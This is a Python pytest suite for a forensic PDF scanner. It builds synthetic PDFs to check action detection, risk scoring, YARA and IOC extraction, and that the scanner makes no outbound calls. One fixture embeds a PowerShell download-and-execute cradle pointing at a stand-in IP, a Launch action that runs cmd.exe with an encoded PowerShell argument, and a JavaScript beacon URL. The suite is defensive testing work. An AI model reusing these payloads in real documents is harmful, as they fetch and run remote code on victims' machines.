"""
Module 4 PDF Hardening & Forensic Regression Invariant Test Suite.

Verifies:
1. Clean PDF triage (remains CLEAN/LOW)
2. High entropy alone does NOT become HIGH_RISK
3. Static PDF actions (/JavaScript, /OpenAction, /Launch, /AA, /GoToR, /SubmitForm, /XFA)
4. Decompressed stream scanning by YARA and IOC services
5. Normalization, serialization, and reporting pipeline integrity
6. Risk engine multi-evidence correlation (explainable, non-hardcoded)
7. Security invariants (zero execution, zero network calls, filename independence, malformed safety)
"""

import io
import os
import zlib
import pytest
from unittest.mock import patch

from module4.services.intake_service import process_file_intake
from module4.services.pdf_service import analyze_pdf_file, is_pdf_file
from module4.services.yara_service import scan_file_with_yara
from module4.services.ioc_service import IOCService
from module4.services.report_service import Module4ReportGenerator
from module4.models.scan import ScanRecord


class MockFileStorage:
    """Mock Flask FileStorage for testing process_file_intake."""
    def __init__(self, filename: str, content: bytes):
        self.filename = filename
        self._stream = io.BytesIO(content)

    def read(self, size: int = -1):
        return self._stream.read(size)


# =============================================================================
# SYNTHETIC TEST FIXTURE FACTORIES (100% STATIC & SAFE)
# =============================================================================

def build_clean_pdf() -> bytes:
    """Creates a minimal valid benign PDF with text and no actions."""
    content = b"BT /F1 12 Tf 72 712 Td (Benign forensic investigation notes.) Tj ET"
    stream_len = len(content)
    return (
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >> endobj\n"
        b"4 0 obj << /Length " + str(stream_len).encode() + b" >>\nstream\n"
        + content + b"\nendstream\nendobj\n"
        b"xref\n0 5\n0000000000 65535 f\n0000000009 00000 n\n0000000056 00000 n\n"
        b"0000000111 00000 n\n0000000204 00000 n\n"
        b"trailer << /Size 5 /Root 1 0 R >>\nstartxref\n310\n%%EOF\n"
    )


def build_pdf_with_js_openaction() -> bytes:
    """Creates a PDF with static /OpenAction and /JavaScript (safe benign string)."""
    js_code = b"app.alert('Safe static test notification');"
    return (
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [4 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Type /Action /S /JavaScript /JS (" + js_code + b") >> endobj\n"
        b"4 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >> endobj\n"
        b"xref\n0 5\n0000000000 65535 f\n0000000009 00000 n\n0000000075 00000 n\n"
        b"0000000130 00000 n\n0000000220 00000 n\n"
        b"trailer << /Size 5 /Root 1 0 R >>\nstartxref\n300\n%%EOF\n"
    )


def build_pdf_with_multiple_actions() -> bytes:
    """Creates a PDF with OpenAction, Launch action, and passive URI."""
    return (
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [4 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Type /Action /S /Launch /F (calc.exe) /NewWindow true >> endobj\n"
        b"4 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /AA << /O 5 0 R >> >> endobj\n"
        b"5 0 obj << /Type /Action /S /URI /URI (https://safe-ioc.forenix.local/report) >> endobj\n"
        b"xref\n0 6\n0000000000 65535 f\n0000000009 00000 n\n0000000075 00000 n\n"
        b"0000000130 00000 n\n0000000215 00000 n\n0000000305 00000 n\n"
        b"trailer << /Size 6 /Root 1 0 R >>\nstartxref\n390\n%%EOF\n"
    )


def build_high_entropy_clean_pdf() -> bytes:
    """Creates a PDF with high Shannon entropy stream, but ZERO active indicators."""
    # High entropy payload: pre-computed pseudo-random dense bytes
    # Repeating a permutation of all 256 bytes produces entropy ~8.0
    random_bytes = bytes([i % 256 for i in range(4096)])
    stream_len = len(random_bytes)
    return (
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >> endobj\n"
        b"4 0 obj << /Length " + str(stream_len).encode() + b" >>\nstream\n"
        + random_bytes + b"\nendstream\nendobj\n"
        b"xref\n0 5\n0000000000 65535 f\n0000000009 00000 n\n0000000056 00000 n\n"
        b"0000000111 00000 n\n0000000204 00000 n\n"
        b"trailer << /Size 5 /Root 1 0 R >>\nstartxref\n4400\n%%EOF\n"
    )


def build_multi_evidence_high_risk_pdf() -> bytes:
    """
    Creates a multi-evidence suspicious PDF with:
    - FlateDecode compressed stream containing suspicious JS, Launch target, and PowerShell string
    - Active OpenAction
    - High entropy payload
    - External IOC URL
    """
    stream_content = (
        b"var payload = 'powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command IEX (New-Object Net.WebClient).DownloadString(\"http://198.51.100.22/script.ps1\")';\n"
        b"app.launchURL('http://198.51.100.22/alert.php', false);\n"
    )
    compressed_stream = zlib.compress(stream_content)
    c_len = len(compressed_stream)

    # Dense high-entropy padding to trigger entropy analysis
    dense_padding = bytes([i % 256 for i in range(2048)])
    p_len = len(dense_padding)

    pdf = (
        b"%PDF-1.5\n"
        b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R /AA << /O 5 0 R >> >>\nendobj\n"
        b"2 0 obj\n<< /Type /Pages /Kids [4 0 R] /Count 1 >>\nendobj\n"
        b"3 0 obj\n<< /Type /Action /S /Launch /F (cmd.exe) /P (/c powershell.exe -Enc SGVsbG8=) >>\nendobj\n"
        b"4 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 6 0 R >>\nendobj\n"
        b"5 0 obj\n<< /Type /Action /S /JavaScript /JS (app.launchURL('http://malware-threat.com/beacon');) >>\nendobj\n"
        b"6 0 obj\n<< /Length " + str(c_len).encode() + b" /Filter /FlateDecode >>\nstream\n"
        + compressed_stream + b"\nendstream\nendobj\n"
        b"7 0 obj\n<< /Length " + str(p_len).encode() + b" >>\nstream\n"
        + dense_padding + b"\nendstream\nendobj\n"
        b"xref\n0 8\n0000000000 65535 f\n"
        b"trailer\n<< /Size 8 /Root 1 0 R >>\nstartxref\n500\n%%EOF\n"
    )
    return pdf


# =============================================================================
# PHASE 7 & 8: FIVE CORE FIXTURE TESTS
# =============================================================================

def test_fixture_1_clean_pdf_is_clean_low_risk():
    """Fixture 1: Clean PDF produces score 0-19 (LOW/CLEAN)."""
    raw_pdf = build_clean_pdf()
    storage = MockFileStorage("clean_document.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    assert "PDF" in record.detected_file_type
    assert record.risk_score < 20
    assert record.severity == "CLEAN"


def test_fixture_2_pdf_with_static_js_openaction():
    """Fixture 2: PDF with JS & OpenAction is detected statically and produces moderate score."""
    raw_pdf = build_pdf_with_js_openaction()
    storage = MockFileStorage("interactive_form.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    result_data = record.get_result_data()
    pdf_info = result_data.get("pdf", {})
    assert pdf_info.get("has_javascript") is True or pdf_info.get("javascript_detected") is True
    assert pdf_info.get("open_action_detected") is True

    # JavaScript (+25) + OpenAction (+15) + PDF Auto-Execution Sequence (+10) -> ~50 pts
    assert record.risk_score >= 35
    assert record.severity in ["MODERATE", "SUSPICIOUS"]


def test_fixture_3_pdf_with_multiple_suspicious_actions():
    """Fixture 3: PDF with OpenAction, Launch, and passive URI detected."""
    raw_pdf = build_pdf_with_multiple_actions()
    storage = MockFileStorage("document_launcher.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    result_data = record.get_result_data()
    pdf_info = result_data.get("pdf", {})
    assert pdf_info.get("launch_action_detected") is True
    assert pdf_info.get("open_action_detected") is True
    assert pdf_info.get("aa_action_detected") is True

    findings = result_data.get("findings", [])
    titles = [f["title"] for f in findings]
    assert any("Launch" in t for t in titles)
    assert any("OpenAction" in t for t in titles)


def test_fixture_4_high_entropy_alone_never_high_risk():
    """Fixture 4: PDF with high entropy ONLY must remain MODERATE and never HIGH_RISK."""
    raw_pdf = build_high_entropy_clean_pdf()
    storage = MockFileStorage("dense_archive.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    result_data = record.get_result_data()
    entropy_info = result_data.get("entropy", {})
    assert entropy_info.get("entropy", 0) >= 7.0

    # Invariant: Entropy alone contributes 0 pts. It must NOT become HIGH_RISK (>=75)
    assert record.risk_score <= 40
    assert record.severity in ["CLEAN", "LOW", "MODERATE"]
    assert record.severity != "HIGH_RISK"


def test_fixture_5_multi_evidence_fixture_naturally_high_risk():
    """Fixture 5: Correlated multi-evidence fixture naturally reaches SUSPICIOUS/HIGH_RISK."""
    raw_pdf = build_multi_evidence_high_risk_pdf()
    storage = MockFileStorage("suspicious_delivery.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    assert record.risk_score >= 60
    assert record.severity in ["SUSPICIOUS", "HIGH_RISK"]
    assert record.confidence in ["MEDIUM", "HIGH"]

    result_data = record.get_result_data()
    pdf_info = result_data.get("pdf", {})
    assert pdf_info.get("has_javascript") is True
    assert pdf_info.get("launch_action_detected") is True
    assert pdf_info.get("open_action_detected") is True

    # YARA matches triggered on decompressed streams
    yara_info = result_data.get("yara", {})
    assert yara_info.get("rules_matched", 0) > 0

    # IOCs extracted from streams
    ioc_info = result_data.get("iocs", {})
    assert ioc_info.get("total_iocs", 0) > 0


# =============================================================================
# PHASE 12: TEST INVARIANTS
# =============================================================================

def test_invariant_1_clean_pdf_not_flagged_for_being_pdf():
    """Clean PDF does not get penalized for simply having PDF format."""
    raw_pdf = build_clean_pdf()
    import tempfile
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as tf:
        tf.write(raw_pdf)
        temp_path = tf.name

    try:
        data, findings = analyze_pdf_file(temp_path, "test_clean.pdf")
        suspicious_findings = [f for f in findings if f.points > 0 and f.severity in ["MEDIUM", "HIGH", "CRITICAL"]]
        assert len(suspicious_findings) == 0
    finally:
        if os.path.exists(temp_path):
            os.remove(temp_path)


def test_invariant_2_high_entropy_alone_not_malware():
    """High entropy without active execution markers caps at moderate risk."""
    raw_pdf = build_high_entropy_clean_pdf()
    storage = MockFileStorage("random_data.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)
    assert record.risk_score < 50


def test_invariant_3_pdf_actions_detected_statically():
    """All static PDF action indicators are detected without execution."""
    raw_pdf = build_multi_evidence_high_risk_pdf()
    import tempfile
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as tf:
        tf.write(raw_pdf)
        temp_path = tf.name

    try:
        data, findings = analyze_pdf_file(temp_path, "multi.pdf")
        assert data["has_javascript"] is True
        assert data["open_action_detected"] is True
        assert data["launch_action_detected"] is True
        assert isinstance(data.get("urls", []), list)
    finally:
        if os.path.exists(temp_path):
            os.remove(temp_path)


def test_invariant_4_5_6_findings_yara_ioc_survive_serialization():
    """PDF findings, YARA matches, and IOCs survive DB serialization and retrieval."""
    raw_pdf = build_multi_evidence_high_risk_pdf()
    storage = MockFileStorage("evidence_check.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    result_data = record.get_result_data()
    assert "findings" in result_data and len(result_data["findings"]) > 0
    assert "yara" in result_data and result_data["yara"]["rules_matched"] > 0
    assert "iocs" in result_data and result_data["iocs"]["total_iocs"] > 0

    # Check that YARA matches structure contains rule_id and description
    match_ids = [m["rule_id"] for m in result_data["yara"]["matches"]]
    assert "FORENIX_SUSPICIOUS_POWERSHELL" in match_ids or len(match_ids) > 0


def test_invariant_7_multiple_findings_reach_risk_engine():
    """Risk engine receives multiple independent categories and correlates them."""
    raw_pdf = build_multi_evidence_high_risk_pdf()
    storage = MockFileStorage("correlation_check.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    result_data = record.get_result_data()
    risk = result_data.get("risk_assessment", {})
    breakdown = risk.get("breakdown", [])
    categories = set(item["category"] for item in breakdown)

    # Must contain multiple distinct forensic categories
    assert len(categories) >= 2
    assert "PDF Analysis" in categories
    assert "YARA" in categories or "IOC Intelligence" in categories


def test_invariant_8_no_double_counting_identical_evidence():
    """Identical evidence does not duplicate points within category caps."""
    raw_pdf = build_multi_evidence_high_risk_pdf()
    storage = MockFileStorage("double_count_test.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    result_data = record.get_result_data()
    risk = result_data.get("risk_assessment", {})
    breakdown = risk.get("breakdown", [])

    # Check distinct finding identity tuples (category, check, title)
    finding_tuples = [(b["category"], b["check"], b["title"]) for b in breakdown]
    assert len(finding_tuples) == len(set(finding_tuples)), "Duplicate findings in breakdown indicates double-counting"


def test_invariant_9_filename_does_not_control_detection():
    """Renaming file does not alter detection results."""
    raw_suspicious = build_multi_evidence_high_risk_pdf()
    raw_clean = build_clean_pdf()

    # Suspicious renamed to innocuous filename
    rec_susp = process_file_intake(MockFileStorage("innocent_invoice.pdf", raw_suspicious), user_id=1)
    assert rec_susp.severity in ["SUSPICIOUS", "HIGH_RISK"]

    # Clean renamed to scary filename
    rec_clean = process_file_intake(MockFileStorage("trojan_ransomware_exploit.pdf", raw_clean), user_id=1)
    assert rec_clean.severity == "CLEAN"


def test_invariant_10_no_sample_special_casing():
    """Arbitrary synthetic PDF with same indicators triggers the exact same logic."""
    raw_pdf = build_pdf_with_multiple_actions()
    rec = process_file_intake(MockFileStorage("random_unique_uuid_99218.pdf", raw_pdf), user_id=1)
    assert rec.risk_score >= 35


def test_invariant_11_extracted_urls_never_fetched():
    """Extracting URLs during PDF and IOC analysis never initiates outbound HTTP requests."""
    raw_pdf = build_multi_evidence_high_risk_pdf()

    with patch("urllib.request.urlopen") as mock_urlopen, \
         patch("requests.get") as mock_get, \
         patch("requests.post") as mock_post:
        storage = MockFileStorage("passive_ioc.pdf", raw_pdf)
        record = process_file_intake(storage, user_id=1)

        mock_urlopen.assert_not_called()
        mock_get.assert_not_called()
        mock_post.assert_not_called()


def test_invariant_12_malformed_pdf_does_not_crash_pipeline():
    """Corrupted and truncated PDF bytes fail gracefully with structured error finding."""
    corrupted_bytes = b"%PDF-1.4\n%corrupt truncated content without xref or trailer"
    storage = MockFileStorage("corrupted.pdf", corrupted_bytes)
    record = process_file_intake(storage, user_id=1)

    assert record.scan_status == "COMPLETED"
    result_data = record.get_result_data()
    assert result_data.get("pdf", {}).get("is_pdf") is True


def test_invariant_13_pdf_and_json_reports_generate_successfully():
    """PDF ReportLab report and JSON dossier render without errors for hardened PDF scans."""
    raw_pdf = build_multi_evidence_high_risk_pdf()
    storage = MockFileStorage("report_test.pdf", raw_pdf)
    record = process_file_intake(storage, user_id=1)

    # Test PDF ReportLab generation
    pdf_stream = io.BytesIO()
    generator = Module4ReportGenerator(record)
    generator.generate(pdf_stream)
    pdf_bytes = pdf_stream.getvalue()

    assert len(pdf_bytes) > 1000
    assert pdf_bytes.startswith(b"%PDF-")

    # Test JSON serialization
    json_data = record.get_result_data()
    assert isinstance(json_data, dict)
    score = json_data["risk_assessment"].get("score") if "score" in json_data["risk_assessment"] else json_data["risk_assessment"].get("heuristic_score")
    assert score == record.risk_score


def test_invariant_14_zero_dangerous_execution_primitives():
    """Codebase audit: verify module4 contains no dangerous execution primitives."""
    import ast
    import inspect
    import module4.services.pdf_service as pdf_svc
    import module4.services.yara_service as yara_svc
    import module4.services.ioc_service as ioc_svc
    import module4.services.risk_engine as risk_eng

    for mod in [pdf_svc, yara_svc, ioc_svc, risk_eng]:
        src = inspect.getsource(mod)
        assert "subprocess.Popen" not in src
        assert "subprocess.call" not in src
        assert "subprocess.run" not in src
        assert "os.system" not in src

        # AST inspection ensures no eval or exec function calls
        tree = ast.parse(src)
        for node in ast.walk(tree):
            if isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
                assert node.func.id not in ("eval", "exec")
